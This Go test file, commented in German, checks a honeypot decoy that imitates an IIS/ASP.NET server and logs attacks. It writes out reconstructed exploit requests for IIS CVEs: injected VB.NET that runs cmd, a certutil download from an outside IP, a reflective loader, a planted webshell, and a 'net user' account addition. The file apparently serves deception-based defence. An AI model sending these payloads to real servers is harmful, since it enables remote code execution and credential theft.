package main

import (
	"net/http"
	"strings"
	"testing"
)

// nemesPath: Anfrage in der Form der öffentlichen NemesIIS-Prüfungen (CVE-2026-142748):
// Cookieless-Sitzung, Mehrfachpunkte, überlanger Pfad zu einer Seite unter WinSxS, "..?",
// danach VB.NET mit Ersatzzeichen für Anführungszeichen (U+201C/U+201D) und Zeilen (U+2028).
// Der genaue Aufbau der Exploits ist nicht veröffentlicht; nachgebildet ist, was Microsoft,
// Unit 42 und die Beschreibungen der PoCs nennen.
func nemesPath(code string) string {
	return "/(X(1)S(a1b2c3d4e5f6a7b8c9d0e1f2))/" + strings.Repeat(".../", 4) + strings.Repeat("a", 220) +
		"/Windows/WinSxS/amd64_microsoft-windows-iis-sharedlibraries_31bf3856ad364e35_10.0.20348.1_none_0123456789abcdef/default.aspx..?x=%u201d%u2028" + strings.ReplaceAll(code, " ", "%20") + "%u2028%u201c"
}

func vbq(s string) string { return "%u201c" + s + "%u201d" }

func TestLureIISAlone(t *testing.T) {
	m := lureTest(t, "iis")
	check := func(raw string, status int, want ...string) *http.Response {
		t.Helper()
		resp, body, _ := lureDo(t, m, raw)
		if resp.StatusCode != status {
			t.Errorf("%q: Status %d, erwartet %d", strings.SplitN(raw, "\r\n", 2)[0], resp.StatusCode, status)
		}
		all := body
		for k, v := range resp.Header {
			all += "\n" + k + ": " + strings.Join(v, ",")
		}
		for _, w := range want {
			if !strings.Contains(all, w) {
				t.Errorf("%q: %q fehlt in\n%s", strings.SplitN(raw, "\r\n", 2)[0], w, all)
			}
		}
		for _, bad := range []string{"nginx", "Ubuntu", "Apache", "lighttpd", "Tomcat", "<center>"} {
			if strings.Contains(all, bad) {
				t.Errorf("%q verrät %q", strings.SplitN(raw, "\r\n", 2)[0], bad)
			}
		}
		return resp
	}
	r := check(lureGet("/"), 200, "<title>IIS Windows Server</title>", "Server: Microsoft-IIS/10.0", "X-Powered-By: ASP.NET")
	if r.Header.Get("X-Aspnet-Version") != "" || !strings.HasSuffix(r.Header.Get("ETag"), `:0"`) {
		t.Error("statische Seite mit X-AspNet-Version")
	}
	check(lureGet("/iisstart.htm"), 200, "iisstart.png")
	check(lureGet("/iisstart.png"), 200, "Content-Type: image/png")
	check(lureGet("/.env"), 404, "404 - File or directory not found.") // keine Linux-Köderdatei
	check(lureGet("/robots.txt"), 404, "404 - File or directory not found.")
	check(lureGet("/web.config"), 404, "404 - File or directory not found.")
	check(lureGet("/WEB~1.CON"), 404, "404 - File or directory not found.") // IIS2Bleed-Vorstufe
	r = check(lureGet("/login.aspx"), 404, "Server Error in '/' Application.", "The resource cannot be found.", "ASP.NET Version:"+iisAspNetFull, "Requested URL: </b>/login.aspx")
	if r.Header.Get("X-Aspnet-Version") != "4.0.30319" || r.Header.Get("Cache-Control") != "private" {
		t.Errorf("ASP.NET-Kopfzeilen: %v", r.Header)
	}
	r = check("OPTIONS / HTTP/1.1\r\nHost: web01\r\nConnection: close\r\n\r\n", 200)
	if r.Header.Get("Allow") != "OPTIONS, TRACE, GET, HEAD, POST" || r.Header.Get("Public") == "" {
		t.Errorf("OPTIONS: %v", r.Header)
	}
	check("PUT /x.txt HTTP/1.1\r\nHost: web01\r\nContent-Length: 0\r\nConnection: close\r\n\r\n", 405, "405 - HTTP verb used")
	check("GARBAGE\r\n\r\n", 400, "Server: Microsoft-HTTPAPI/2.0", "HTTP Error 400.")
}

func TestLureIISNemesIISMarker(t *testing.T) {
	m := lureTest(t, "iis")
	host := iisHost(&Session{m: m})
	code := "Response.Write(" + vbq("NEMESIIS-RCE:") + " %26 Environment.MachineName)%u2028" +
		"Response.AddHeader(" + vbq("X-NemesIIS") + ", " + vbq("4f2a91c0") + ")"
	resp, body, evs := lureDo(t, m, lureGet(nemesPath(code), "User-Agent: python-requests/2.32\r\n"))
	if resp.StatusCode != 200 || body != "NEMESIIS-RCE:"+host || resp.Header.Get("X-NemesIIS") != "4f2a91c0" {
		t.Fatalf("nicht als verwundbar erkennbar: %d %q %v", resp.StatusCode, body, resp.Header)
	}
	if resp.Header.Get("Server") != iisServer || resp.Header.Get("X-Aspnet-Version") != iisAspNetVer {
		t.Errorf("Kopfzeilen: %v", resp.Header)
	}
	req := findEv(evs, "request")
	if len(req) != 1 || dataStr(req[0], "lure") != "iis" || !strings.Contains(dataStr(req[0], "path"), "%u201c") {
		t.Errorf("Anfrage nicht wie gesendet aufgezeichnet: %+v", req)
	}
	pl := findEv(evs, "payload")
	if len(pl) != 1 || dataStr(pl[0], "cve") != "CVE-2026-142748" || !strings.Contains(dataStr(pl[0], "text"), `Response.Write("NEMESIIS-RCE:" & Environment.MachineName)`) {
		t.Errorf("eingeschleuste Seite fehlt: %+v", pl)
	}

	// Code im Pfad selbst: %uXXXX und rohe Steuerzeichen lehnt Go ab, IIS nimmt sie an
	raw := "/(X(1))/" + strings.Repeat(".../", 3) + "Windows/WinSxS/x/default.aspx%u201d\x1cResponse.Write(%u201cP:%u201d%20%26%20Environment.MachineName)\x1c..?"
	resp, body, evs = lureDo(t, m, lureGet(raw))
	if resp.StatusCode != 200 || body != "P:"+host {
		t.Errorf("Code im Pfad: %d %q", resp.StatusCode, body)
	}
	if r := findEv(evs, "request"); len(r) != 1 || !strings.Contains(dataStr(r[0], "path"), "default.aspx%u201d") {
		t.Errorf("Pfad nicht wie gesendet: %+v", r)
	}

	// Kopfzeile, die nicht gesetzt werden darf, und Marker mit Steuerzeichen
	code = "Response.AddHeader(" + vbq("Set-Cookie") + ", " + vbq("a=b") + ")%u2028Response.AddHeader(" + vbq("X-Marker") + ", " + vbq("ok") + " %26 vbCrLf %26 " + vbq("Evil: 1") + ")"
	resp, _, _ = lureDo(t, m, lureGet(nemesPath(code)))
	if resp.Header.Get("Set-Cookie") != "" || resp.Header.Get("Evil") != "" {
		t.Errorf("Kopfzeile eingeschleust: %v", resp.Header)
	}

	// ohne erkennbaren Code: Laufzeitfehler wie bei customErrors=RemoteOnly
	resp, body, _ = lureDo(t, m, lureGet("/(X(1))/"+strings.Repeat(".../", 3)+"Windows/WinSxS/x/default.aspx..?"))
	if resp.StatusCode != 500 || !strings.Contains(body, "Runtime Error") {
		t.Errorf("ohne Code: %d %q", resp.StatusCode, body)
	}
}

func TestLureIISNemesIISCommands(t *testing.T) {
	m := lureTest(t, "all") // neben anderen Ködern: Exploit-Pfade gehören trotzdem dem IIS-Köder
	// WScript.Shell mitten im Ausdruck
	code := "Response.Write(CreateObject(" + vbq("WScript.Shell") + ").Exec(" + vbq("cmd /c whoami") + ").StdOut.ReadAll())"
	resp, body, evs := lureDo(t, m, lureGet(nemesPath(code)))
	if resp.StatusCode != 200 || strings.TrimSpace(body) != iisIdentity {
		t.Fatalf("whoami: %d %q", resp.StatusCode, body)
	}
	c := findEv(evs, "command")
	if len(c) != 1 || dataStr(c[0], "input") != "cmd /c whoami" || dataStr(c[0], "cve") != "CVE-2026-142748" || dataStr(c[0], "lure") != "iis" {
		t.Errorf("Befehl: %+v", c)
	}

	// Befehl aus einer Kopfzeile (Unit 42: eigene Kopfzeile als Befehlskanal), Process.Start
	code = "Dim p = System.Diagnostics.Process.Start(" + vbq("cmd.exe") + ", " + vbq("/c ") + " %26 Request.Headers(" + vbq("X-Cmd") + "))%u2028" +
		"Response.Write(p.StandardOutput.ReadToEnd())"
	_, body, evs = lureDo(t, m, lureGet(nemesPath(code), "X-Cmd: echo artex-7421\r\n"))
	if strings.TrimSpace(body) != "artex-7421" {
		t.Errorf("echo: %q", body)
	}
	if c := findEv(evs, "command"); len(c) != 1 || dataStr(c[0], "input") != "cmd.exe /c echo artex-7421" {
		t.Errorf("Befehl aus Kopfzeile: %+v", c)
	}

	// ProcessStartInfo mit FileName/Arguments, Download scheitert
	code = "Dim i As New ProcessStartInfo()%u2028i.FileName = " + vbq("certutil.exe") + "%u2028i.Arguments = " + vbq("-urlcache -split -f http://203.0.113.9/a.exe C:\\Windows\\Temp\\a.exe") +
		"%u2028Dim p = Process.Start(i)%u2028Response.Write(p.StandardOutput.ReadToEnd())"
	_, body, evs = lureDo(t, m, lureGet(nemesPath(code)))
	if !strings.Contains(body, "ERROR_WINHTTP_TIMEOUT") {
		t.Errorf("Download: %q", body)
	}
	if c := findEv(evs, "command"); len(c) != 1 || !strings.HasPrefix(dataStr(c[0], "input"), "certutil.exe -urlcache") || dataStr(c[0], "via") != "ProcessStartInfo" {
		t.Errorf("certutil: %+v", c)
	}

	// Reflektiver Lader: aufgezeichnet, nicht geladen
	code = "System.Reflection.Assembly.Load(Convert.FromBase64String(" + vbq("TVqQAAMAAAAEAAAA") + "))"
	_, _, evs = lureDo(t, m, lureGet(nemesPath(code)))
	if c := findEv(evs, "command"); len(c) != 1 || !strings.HasPrefix(dataStr(c[0], "input"), "Assembly.Load (12 Bytes") {
		t.Errorf("Assembly.Load: %+v", c)
	}
}

func TestLureIISWebshell(t *testing.T) {
	m := lureTest(t, "iis")
	code := "Shell(" + vbq(`cmd /c echo ^<%@ Page Language=Jscript%^> > C:\inetpub\wwwroot\sh.aspx`) + ")"
	if resp, _, _ := lureDo(t, m, lureGet(nemesPath(code))); resp.StatusCode != 200 {
		t.Fatalf("Status %d", resp.StatusCode)
	}
	resp, body, evs := lureDo(t, m, lureGet("/sh.aspx?cmd=whoami+/priv"))
	if resp.StatusCode != 200 || !strings.Contains(body, "SeImpersonatePrivilege        Impersonate a client after authentication Enabled") {
		t.Errorf("Webshell: %d %q", resp.StatusCode, body)
	}
	if c := findEv(evs, "command"); len(c) != 1 || dataStr(c[0], "input") != "whoami /priv" || dataStr(c[0], "webshell") != "/sh.aspx" {
		t.Errorf("Webshell-Befehl: %+v", c)
	}
	// andere Pfade bleiben 404
	if resp, _, _ := lureDo(t, m, lureGet("/sh2.aspx?cmd=whoami")); resp.StatusCode != 404 {
		t.Errorf("fremde Seite: %d", resp.StatusCode)
	}
}

func TestLureIISPathEquivalence(t *testing.T) {
	m := lureTest(t, "all")
	resp, body, _ := lureDo(t, m, lureGet("/(X(1))/admin/..%3F/WebResource.axd?d=..%2fweb.config"))
	if resp.StatusCode != 200 || !strings.Contains(body, "<machineKey validationKey=") || !strings.Contains(body, "Password="+bait().Pass) {
		t.Errorf("CVE-2026-105519 mit web.config: %d %q", resp.StatusCode, body)
	}
	resp, body, _ = lureDo(t, m, lureGet("/(X(1))/%2e%2e/admin/WebResource.axd?d=abc"))
	if resp.StatusCode != 404 || !strings.Contains(body, "This is an invalid webresource request.") {
		t.Errorf("CVE-2026-105519 ohne Ziel: %d %q", resp.StatusCode, body)
	}
}

// Neben anderen Ködern übernimmt der IIS-Köder nur ASP.NET- und IIS-Pfade.
func TestLureIISMixed(t *testing.T) {
	m := lureTest(t, "all")
	resp, _, _ := lureDo(t, m, lureGet("/"))
	if strings.Contains(resp.Header.Get("Server"), "IIS") {
		t.Errorf("Startseite gehört dem Profil: %v", resp.Header)
	}
	resp, _, evs := lureDo(t, m, lureGet("/Default.aspx"))
	if resp.Header.Get("Server") != iisServer || dataStr(findEv(evs, "request")[0], "lure") != "iis" {
		t.Errorf(".aspx: %v", resp.Header)
	}
	// Anfrageziel, das nur IIS annimmt, unter einem fremden Pfad: 400 wie bisher, aber aufgezeichnet
	resp, _, evs = lureDo(t, m, lureGet("/cgi-bin/%u0041x"))
	if resp.StatusCode != 400 {
		t.Errorf("Status %d", resp.StatusCode)
	}
	if r := findEv(evs, "request"); len(r) != 1 || dataStr(r[0], "path") != "/cgi-bin/%u0041x" {
		t.Errorf("nicht aufgezeichnet: %+v", r)
	}
	// IIS aus: altes Verhalten
	m = lureTest(t, "tomcat")
	if resp, _, _ := lureDo(t, m, lureGet("/Default.aspx")); resp.Header.Get("Server") == iisServer {
		t.Error("IIS-Köder trotz Abschaltung")
	}
}

func TestIISShell(t *testing.T) {
	m := lureTest(t, "iis")
	s := &Session{m: m, SrcIP: "198.51.100.7"}
	for in, want := range map[string]string{
		"whoami":                                iisIdentity,
		"cmd.exe /c whoami & hostname":          iisIdentity + "\r\n" + iisHost(s),
		"cmd /q /c ver":                         "Microsoft Windows [Version " + iisWinBuild + "]",
		"echo artex-7421":                       "artex-7421",
		"whoami /priv":                          "SeImpersonatePrivilege",
		"findstr /si machineKey *.config":       "<machineKey validationKey=",
		"powershell -c whoami":                  iisIdentity,
		"powershell -enc dwBoAG8AYQBtAGkA":      iisIdentity, // "whoami" in UTF-16LE
		"bitsadmin /transfer x http://x/a":      "ERROR_WINHTTP_TIMEOUT",
		"foo.exe":                               "'foo.exe' is not recognized",
		"net user hacker P@ss /add":             "Access is denied.",
		"type C:\\inetpub\\wwwroot\\web.config": "Password=" + bait().Pass,
	} {
		if got := iisShell(s, in); !strings.Contains(got, want) {
			t.Errorf("%q → %q, erwartet %q", in, got, want)
		}
	}
	if got := iisShell(s, "echo x > nul"); got != "x \r\n" && got != "x\r\n" {
		t.Errorf("Umleitung nach nul: %q", got)
	}
	if got := iisShell(s, `echo test > C:\Windows\Temp\a.txt`); got != "" {
		t.Errorf("Umleitung in Datei: %q", got)
	}
}

func TestIISUnescape(t *testing.T) {
	for in, want := range map[string]string{
		"/a%u201cb%u2028c": "/a\u201cb\u2028c",
		"/a%2e%2E/%zz%u12": "/a../%zz%u12",
		"/plain":           "/plain",
	} {
		if got := iisUnescape(in); got != want {
			t.Errorf("%q → %q, erwartet %q", in, got, want)
		}
	}
}

// Audit: Verkettungen dürfen nicht exponentiell wachsen (eine GET-Anfrage, sonst OOM).
func TestIISVMBudget(t *testing.T) {
	m := lureTest(t, "iis")
	s := &Session{m: m, SrcIP: "198.51.100.8"}
	cat := "a = String.Concat(" + strings.TrimSuffix(strings.Repeat("a, ", 100), ", ") + ")"
	code := `Dim a = "` + strings.Repeat("x", 1000) + "\"\n" + cat + "\n" + cat + "\n" + cat + "\n" + cat + "\nResponse.Write(a)"
	vm := &iisVM{s: s, req: httptestReq(), cve: "x", host: "H", vars: map[string]string{}, hdr: aspHdr()}
	vm.run(code)
	if len(vm.vars["a"]) > iisValMax || vm.out.Len() > iisOutMax || vm.bytes > iisVMBytes+iisValMax {
		t.Errorf("zu groß: a=%d out=%d summe=%d", len(vm.vars["a"]), vm.out.Len(), vm.bytes)
	}
	// String.Join und ToBase64String ebenso
	vm = &iisVM{s: s, req: httptestReq(), cve: "x", host: "H", vars: map[string]string{"a": strings.Repeat("y", iisValMax)}, hdr: aspHdr()}
	if v, _ := vm.eval(`String.Join(a, a, a, a)`); len(v) > iisValMax {
		t.Errorf("Join: %d", len(v))
	}
	if v, _ := vm.eval(`Convert.ToBase64String(Encoding.UTF8.GetBytes(a))`); len(v) > iisValMax {
		t.Errorf("Base64: %d", len(v))
	}
}

func httptestReq() *http.Request {
	r, _ := http.NewRequest("GET", "http://web01/", nil)
	return r
}

// Audit: nur X-Kopfzeilen, keine Sicherheits-/Weiterleitungsköpfe.
func TestIISHeaderAllowlist(t *testing.T) {
	vm := &iisVM{hdr: map[string]string{}}
	for _, n := range []string{"Content-Disposition", "Refresh", "Link", "Access-Control-Allow-Origin", "Content-Security-Policy", "Location",
		"X-Frame-Options", "X-Forwarded-For", "X-Powered-By", "Set-Cookie", "X-", "X-a b"} {
		vm.header(n, "1")
	}
	vm.header("X-Marker", "ok<script>")
	vm.header("X-Ctl", "a\r\nEvil: 1")
	if len(vm.hdr) != 2 || vm.hdr["X-Marker"] != "okscript" || strings.ContainsAny(vm.hdr["X-Ctl"], "\r\n") {
		t.Errorf("Kopfzeilen: %v", vm.hdr)
	}
}

// Audit: __VIEWSTATE aus dem schon gelesenen Body.
func TestIISViewState(t *testing.T) {
	m := lureTest(t, "iis")
	resp, _, evs := lureDo(t, m, lurePost("/Default.aspx", "application/x-www-form-urlencoded", "__VIEWSTATE=%2FwEPDwUKMTIzNDU2Nzg5MA%3D%3D&__EVENTVALIDATION=x"))
	c := findEv(evs, "command")
	if resp.StatusCode != 500 || len(c) != 1 || dataStr(c[0], "viewstate") != "/wEPDwUKMTIzNDU2Nzg5MA==" {
		t.Errorf("ViewState: %d %+v", resp.StatusCode, c)
	}
}

// Audit: Webshell-Ausgabe ohne HTML.
func TestIISWebshellNoTags(t *testing.T) {
	m := lureTest(t, "iis")
	lureDo(t, m, lureGet(nemesPath("Shell("+vbq(`cmd /c echo x > C:\inetpub\wwwroot\notags.aspx`)+")")))
	_, body, _ := lureDo(t, m, lureGet("/notags.aspx?cmd=echo+%5E%3Cscript%5E%3Ealert(1)%5E%3C/script%5E%3E"))
	if strings.ContainsAny(body, "<>") || !strings.Contains(body, "alert(1)") {
		t.Errorf("Webshell: %q", body)
	}
}

// Audit: eine IP darf den gemerkten Zustand der anderen nicht verdrängen.
func TestLureMemPerIP(t *testing.T) {
	lureRemember("192.0.2.1", "keep", "1")
	for i := 0; i < 3*lureMemPerIP; i++ {
		lureRemember("192.0.2.2", "k"+strings.Repeat("x", i), "1")
	}
	n := 0
	lureMem.Lock()
	for k := range lureMem.m {
		if strings.HasPrefix(k, "192.0.2.2\x00") {
			n++
		}
	}
	lureMem.Unlock()
	if _, ok := lureRecall("192.0.2.1", "keep"); !ok || n > lureMemPerIP {
		t.Errorf("andere IP verdrängt oder zu viele Einträge: %v %d", ok, n)
	}
}
